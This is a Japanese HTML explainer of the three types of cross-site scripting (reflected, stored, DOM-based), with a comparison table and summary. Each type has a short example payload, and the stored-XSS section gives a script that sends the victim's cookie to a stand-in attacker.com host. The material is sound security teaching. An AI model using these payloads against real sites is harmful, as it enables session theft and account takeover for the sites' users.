<html>
<body>
<strong>XSS（Cross-Site Scripting）</strong> は、Webアプリケーションにスクリプトを仕込んで、被害者のブラウザで不正に実行させる脆弱性です。<br>
大きく分けると <strong>3種類</strong> が代表的です。</p>
<hr>
<h2>🔹 1. 反射型 XSS（Reflected XSS）</h2>
<ul>
<li>
<p><strong>仕組み</strong><br>
攻撃者が用意した悪意ある URL にスクリプトを仕込み、それをクリックした被害者のブラウザで即座にスクリプトが実行されるタイプ。<br>
入力 → サーバ → 即レスポンス → ブラウザ実行 の流れ。</p>
</li>
<li>
<p><strong>特徴</strong></p>
<ul>
<li>
<p>被害は「リンクを踏んだ人」に限定される</p>
</li>
<li>
<p>攻撃にはユーザーの操作（クリック）が必要</p>
</li>
</ul>
</li>
<li>
<p><strong>例</strong></p>
<pre><code>http://example.com/search?q=&lt;script&gt;alert(1)&lt;/script&gt;
</code></pre>
</li>
</ul>
<hr>
<h2>🔹 2. 格納型 XSS（Stored / Persistent XSS）</h2>
<ul>
<li>
<p><strong>仕組み</strong><br>
攻撃者が仕込んだスクリプトが <strong>サーバに保存される</strong>（掲示板の投稿、コメント、プロフィール欄など）。<br>
そのデータを閲覧した他ユーザーのブラウザでスクリプトが実行される。</p>
</li>
<li>
<p><strong>特徴</strong></p>
<ul>
<li>
<p>被害範囲が広い（ページを閲覧したすべてのユーザーが影響を受ける）</p>
</li>
<li>
<p>永続的で深刻な被害につながりやすい</p>
</li>
</ul>
</li>
<li>
<p><strong>例</strong><br>
掲示板に</p>
<pre><code class="language-html">&lt;script&gt;document.location='http://attacker.com/steal?cookie='+document.cookie&lt;/script&gt;
</code></pre>
<p>と書き込む</p>
</li>
</ul>
<hr>
<h2>🔹 3. DOM型 XSS（DOM-based XSS）</h2>
<ul>
<li>
<p><strong>仕組み</strong><br>
サーバを介さず、クライアント側（JavaScript）の <strong>DOM操作の仕方</strong> によって発生する。<br>
例: <code inline="">location.hash</code> や <code inline="">document.URL</code> の値を <code inline="">innerHTML</code> にそのまま埋め込むなど。</p>
</li>
<li>
<p><strong>特徴</strong></p>
<ul>
<li>
<p>サーバのレスポンスにはスクリプトが含まれない</p>
</li>
<li>
<p>JavaScriptの処理の仕方が原因</p>
</li>
<li>
<p>クライアントサイドでのみ完結する</p>
</li>
</ul>
</li>
<li>
<p><strong>例</strong></p>
<pre><code>http://example.com/page.html#&lt;img src=x onerror=alert(1)&gt;
</code></pre>
</li>
</ul>
<hr>
<h2>🔹 違いを整理</h2>

種類 | 仕込み場所 | 実行タイミング | 被害範囲
-- | -- | -- | --
反射型 | リクエストパラメータ | 即時（レスポンスに反映された時） | そのリンクを踏んだユーザー
格納型 | サーバに保存されるデータ | 閲覧時 | 多数のユーザーに被害が及ぶ
DOM型 | ブラウザ内のDOM処理 | クライアントサイドでの描画時 | 実装依存（ユーザー操作次第）


<hr>
<p>✅ まとめ</p>
<ul>
<li>
<p><strong>反射型</strong>：即時型、一時的（ユーザーがリンクを踏む必要がある）</p>
</li>
<li>
<p><strong>格納型</strong>：保存型、危険度大（多人数に被害が広がる）</p>
</li>
<li>
<p><strong>DOM型</strong>：クライアント側処理由来、サーバレスでも発生</p>
</li>
</ul>
<hr>

</body>
</html>